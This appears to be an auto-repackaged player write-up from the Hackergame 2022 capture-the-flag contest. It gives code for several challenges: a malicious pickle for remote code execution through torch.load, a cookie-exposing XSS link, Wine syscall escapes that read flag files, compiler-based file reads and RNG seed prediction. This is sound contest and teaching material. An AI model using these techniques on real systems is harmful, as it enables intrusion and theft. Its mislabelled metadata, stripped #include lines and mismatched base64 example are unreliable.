# wp

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-798F911624EF8D96`
> Repository: USTC-Hackergame/hackergame2022-writeups
> Original path: players/mcfx/wp.md
> Source: https://github.com/USTC-Hackergame/hackergame2022-writeups/blob/8dd02cd4a1e1208d9e6e2c2c84953ef85845af07/players/mcfx/wp.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `rsa`
**Platform:** Unknown
**Difficulty:** 

## Description

打开 F12，给 const TIME_LIMITS = [2, 1, 0.1, 0]; 这句下个断点，然后可以在旁边把他的值改掉，之后就很简单了。

## Concept

打开 F12，给 const TIME_LIMITS = [2, 1, 0.1, 0]; 这句下个断点，然后可以在旁边把他的值改掉，之后就很简单了。

## Objective

Reproduce the documented solution for wp and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 家目录里的秘密
- HeiLang
- Xcaptcha
- LaTeX 机器人

## Tools

sqlmap, netcat, python, pwntools, objdump, file, gmpy2, pycryptodome, z3

## Phases

### analysis: 家目录里的秘密

flag1 可以用 grep -rn "<REDACTED_FLAG>" 找到。 flag2 推测是 rclone 的 ftp 密码。把配置拷出来，用 nc 手动模拟一个 ftp 服务器就能看到 rclone 传过来的密码了：

```bash
# nc -lvp 9999
Connection from 127.0.0.1:62539
220 Welcome to TEST FTP
USER user
331 Password required.
PASS <REDACTED_FLAG>
```

### analysis: HeiLang

把那一大坨换成这个就好了。

```python
cmds = '''那一大坨'''
for line in cmds.split('\n'):
    x, y = line.split(' = ')
    for z in map(lambda x: int(x.strip()), x[2:-1].split('|')):
        a[z] = int(y)
```

### analysis: Xcaptcha

往 F12 里面粘贴这个，手速快点就行。

```js
for (var i = 1; i <= 3; i++) {
    a = document.getElementById('captcha' + i)
    b = a.parentElement.children[0].innerText
    c = b.substr(0, b.length - 6).split('+')
    a.value = (BigInt(c[0]) + BigInt(c[1])).toString()
}
document.getElementById('submit').click();
```

### analysis: LaTeX 机器人

第一问：\<REDACTED_FLAG>。 第二问，可以搜索到有一个 \verbatiminput 命令，但是需要 verbatim 这个宏包。虽然不能 \usepackage，但是可以把他的内容全部粘进来。

Documented artifact:
$$ \makeatletter
这里放 verbatim.sty 的内容，记得删掉行末的 %
\makeatother
\<REDACTED_FLAG> $$

### analysis: 安全的在线测评

第一问可以直接把答案文件读出来然后输出，然后看到 flag 才发现，原来预期解大概是通过 #include "../data/static.out" 直接读出来。 第二问大概只能用编译器读文件了，经过一番搜索，发现可以在内嵌汇编里面使用 .incbin 直接把原始的 binary 嵌进文件，于是就可以做了。

```c
#include
#include
#include

unsigned _st=
#include "../data/static.in"
,_d0=
#include "../data/dynamic0.in"
,_d1=
#include "../data/dynamic1.in"
,_d2=
#include "../data/dynamic2.in"
,_d3=
#include "../data/dynamic3.in"
,_d4=
#include "../data/dynamic4.in"
;

int main(){
    char b[1000];
    unsigned a=0;
    scanf("%s",b);
    int len=strlen(b);
    for(int i=0;i<len;i++)a=a*10+(b[i]-48);
    int cas;
    if(a==_st){
        const char*v[10]={"/bin/cat","./data/static.out",NULL},*e[1]={NULL};
        execve(v[0],v,e);
    }else{
        if(a==_d0)cas=0;
        if(a==_d1)cas=1;
        if(a==_d2)cas=2;
        if(a==_d3)cas=3;
        if(a==_d4)cas=4;
    }
    //return 0;
    char*output;
    __asm volatile(
        "jmp work\n"
        "out0:\n call outa0\n outa0:\n popq %%rax \n addq $6,%%rax \n ret \n .incbin \"data/dynamic0.out\"\n"
        "out1:\n call outa1\n outa1:\n popq %%rax \n addq $6,%%rax \n ret \n .incbin \"data/dynamic1.out\"\n"
        "out2:\n call outa2\n outa2:\n popq %%rax \n addq $6,%%rax \n ret \n .incbin \"data/dynamic2.out\"\n"
        "out3:\n call outa3\n outa3:\n popq %%rax \n addq $6,%%rax \n ret \n .incbin \"data/dynamic3.out\"\n"
        "out4:\n call outa4\n outa4:\n popq %%rax \n addq $6,%%rax \n ret \n .incbin \"data/dynamic4.out\"\n"
        "work:\n"
        "cmpq $0,%1\n"
        "jne not0\n"
        "call out0\n"
        "jmp final\n"
        "not0:\n"
        "cmpq $1,%1\n"
        "jne not1\n"
        "call out1\n"
        "jmp final\n"
        "not1:\n"
        "cmpq $2,%1\n"
        "jne not2\n"
        "call out2\n"
        "jmp final\n"
        "not2:\n"
        "cmpq $3,%1\n"
        "jne not3\n"
        "call out3\n"
        "jmp final\n"
        "not3:\n"
        "call out4\n"
        "final:\n"
        "movq %%rax, %0\n"
        :"=r"(output):"r"((long)cas):"rax"
    );
    write(1,output,310);
}
```

### analysis: 微积分计算小练习

简单 xss。 http://{target_ip}:10056/share?result=MDo8aW1nIHNyYz0yIG9uZXJyb3I9J2RvY3VtZW50LmdldEVsZW1lbnRCeUlkKCJncmVldGluZyIpLmlubmVySFRNTD1kb2N1bWVudC5jb29raWU7Jz4=

```python
> base64.b64encode(b'0:')
b'MDo8aW1nIHNyYz0yIG9uZXJyb3I9J2RvY3VtZW50LmdldEVsZW1lbnRCeUlkKCJncmVldGluZyIpLmlubmVySFRNTD1kb2N1bWVudC5jb29raWU7Jz4='
```

### analysis: 杯窗鹅影

Wine 里面可以直接通过 syscall 来执行 Linux 的系统调用。 Flag1： Flag2：

```c
#include 

char fn[100]="/flag1",buf[1001];
long long fd;

int main() {
    printf("Hello, world!\n");
    __asm volatile(
        "movq %1,%%rdi\n"
        "movq $2,%%rax\n"
        "movq $0,%%rsi\n"
        "movq $0,%%rdx\n"
        "syscall\n"
        "movq %%rax,%0\n"
        :"=r"(fd):"r"(fn):"rax","rsi","rdi","rdx"
    );
    printf("fd=%d\n",fd);
    printf("%02x%02x\n",(unsigned char)(buf[0]),(unsigned char)(buf[1]));
    __asm volatile(
        "movq %0,%%rsi\n"
        "movq %1,%%rdi\n"
        "movq $0,%%rax\n"
        "movq $1000,%%rdx\n"
        "syscall\n"
        ::"r"(buf),"r"(fd):"rax","rsi","rdi","rdx"
    );
    printf("%02x%02x\n",(unsigned char)(buf[0]),(unsigned char)(buf[1]));
    buf[1000]=0;
    puts(buf);
    return 0;
}
```

### analysis: 杯窗鹅影 (command 2)

Wine 里面可以直接通过 syscall 来执行 Linux 的系统调用。 Flag1： Flag2：

```c
#include 

const char fn[100]="/readflag";
const char*args[]={fn,NULL};

int main() {
    printf("Hello, world!\n");
    __asm volatile(
        "movq %0,%%rdi\n"
        "movq %1,%%rsi\n"
        "movq $59,%%rax\n"
        "movq %%rsi,%%rdx\n"
        "addq $8,%%rdx\n"
        "syscall\n"
        ::"r"(fn),"r"(args):"rax","rsi","rdi","rdx"
    );
    return 0;
}
```

### analysis: 蒙特卡罗轮盘赌

注意到使用的种子是 (unsigned)time(0) + clock()，而 clock() 在程序刚开始运行时较小，于是可以枚举可能的种子，提前生成好 5 次游戏的结果。

```c
#include 
#include 
#include 
#include 

double rand01()
{
	return (double)rand() / RAND_MAX;
}

int main(int argc,char**argv)
{
	srand(atoi(argv[1]));
	int games = 5;
	int win = 0;
	int lose = 0;
	char target[20];
	char guess[2000];
	for (int i = games; i > 0; i--) {
		int M = 0;
		int N = 400000;
		for (int j = 0; j < N; j++) {
			double x = rand01();
			double y = rand01();
			if (x*x + y*y < 1) M++;
		}
		double pi = (double)M / N * 4;
		printf("%1.5f\n", pi);
	}
	return 0;
}
```

### analysis: 蒙特卡罗轮盘赌 (command 2)

注意到使用的种子是 (unsigned)time(0) + clock()，而 clock() 在程序刚开始运行时较小，于是可以枚举可能的种子，提前生成好 5 次游戏的结果。

```python
import os, time, subprocess

s = int(time.time())
f = {}
for i in range(5000):
    f[s + i] = subprocess.getoutput('./t2 %d' % (s + i)).split()
open('data.txt', 'w').write(repr(f))
```

### analysis: 蒙特卡罗轮盘赌 (command 3)

注意到使用的种子是 (unsigned)time(0) + clock()，而 clock() 在程序刚开始运行时较小，于是可以枚举可能的种子，提前生成好 5 次游戏的结果。

```python
from pwn import *

r = remote('{target_ip}', 10091)
r.recvuntil('token: ')
r.sendline(open('../token.txt').read())
g = []
for i in range(2):
    r.recvuntil(b'\xef\xbc\x9a')
    r.sendline(b'2.33333')
    r.recvuntil(b'\xef\xbc\x9a')
    g.append(r.recvline().strip().decode())

for _, o in eval(open('data.txt').read()).items():
    if g[0] == o[0] and g[1] == o[1]:
        break
for i in range(2, 5):
    r.recvuntil(b'\xef\xbc\x9a')
    r.sendline(o[i])
r.interactive()
```

### analysis: 二次元神经网络

torch.load 会调用 pickle 反序列化，于是可以 RCE。

```python
import io, os, json, base64

import torch
import matplotlib
import matplotlib.image

pixels = torch.load("dataset/pixels_10.pt")
n_samples = 10
predictions = pixels.clamp(0, 1)

gen_imgs = []
for i in range(n_samples):
    out_io = io.BytesIO()
    matplotlib.image.imsave(out_io, predictions[i].numpy(), format="png")
    png_b64 = base64.b64encode(out_io.getvalue()).decode()
    gen_imgs.append(png_b64)

result = json.dumps({"gen_imgs_b64": gen_imgs})

poc = '''class genpoc(object):
    def __reduce__(self):
        s = "open('/tmp/result.json','w').write('XXX')"
        return (eval, (s,))

poc = pickle.dumps(genpoc())
open('archive/data.pkl', 'wb').write(poc)'''

open('gen_poc.py', 'w').write(poc.replace('XXX', result.replace('"', '\\"')))
os.system('python gen_poc.py')
```

## Source

- Repository: `USTC-Hackergame/hackergame2022-writeups`
- Path: `players/mcfx/wp.md`
- Commit: `8dd02cd4a1e1208d9e6e2c2c84953ef85845af07`
- URL: https://github.com/USTC-Hackergame/hackergame2022-writeups/blob/8dd02cd4a1e1208d9e6e2c2c84953ef85845af07/players/mcfx/wp.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
